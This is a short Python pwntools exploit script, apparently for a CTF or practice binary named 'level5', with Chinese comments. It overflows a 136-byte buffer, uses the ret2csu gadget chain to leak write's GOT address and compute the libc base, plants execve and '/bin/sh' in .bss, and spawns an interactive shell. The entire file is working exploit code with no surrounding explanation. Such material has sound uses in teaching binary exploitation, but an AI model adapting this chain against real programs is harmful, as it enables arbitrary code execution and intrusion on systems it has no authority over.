# exp5.py
from pwn import *
import time

context.arch = 'amd64'
context.log_level = 'debug'

elf  = ELF('./level5')
libc = ELF('/lib64/libc.so.6')        # CentOS 7 的 64 位 glibc 2.17

write_got = elf.got['write']
read_got  = elf.got['read']
main_addr = elf.symbols['main']
bss_base  = elf.bss()

csu_front = 0x400600
csu_end   = 0x40061a
offset    = 0x80 + 8                  # 136

p = process('./level5')

def csu(rbx, rbp, r12, r13, r14, r15, last):
    payload  = b'A' * offset
    payload += p64(csu_end)
    payload += p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    payload += p64(csu_front)
    payload += b'A' * 0x38            # add rsp,8 + 6 个 pop
    payload += p64(last)
    p.send(payload)                   # 必须 send，不能 sendline
    time.sleep(0.5)

p.recvuntil(b'Hello, World\n')

# ① write(1, write_got, 8)
csu(0, 1, write_got, 8, write_got, 1, main_addr)
leak = u64(p.recvn(8))
assert leak & 0xfff == libc.symbols['write'] & 0xfff, "泄漏不对"
libc_base   = leak - libc.symbols['write']
execve_addr = libc_base + libc.symbols['execve']
log.success('write=%#x base=%#x execve=%#x' % (leak, libc_base, execve_addr))

# ② read(0, bss, 16) → [bss]=execve, [bss+8]="/bin/sh"
p.recvuntil(b'Hello, World\n')
csu(0, 1, read_got, 16, bss_base, 0, main_addr)
p.send(p64(execve_addr) + b'/bin/sh\x00')

# ③ execve(bss+8, 0, 0)
p.recvuntil(b'Hello, World\n')
csu(0, 1, bss_base, 0, 0, bss_base + 8, main_addr)

p.interactive()



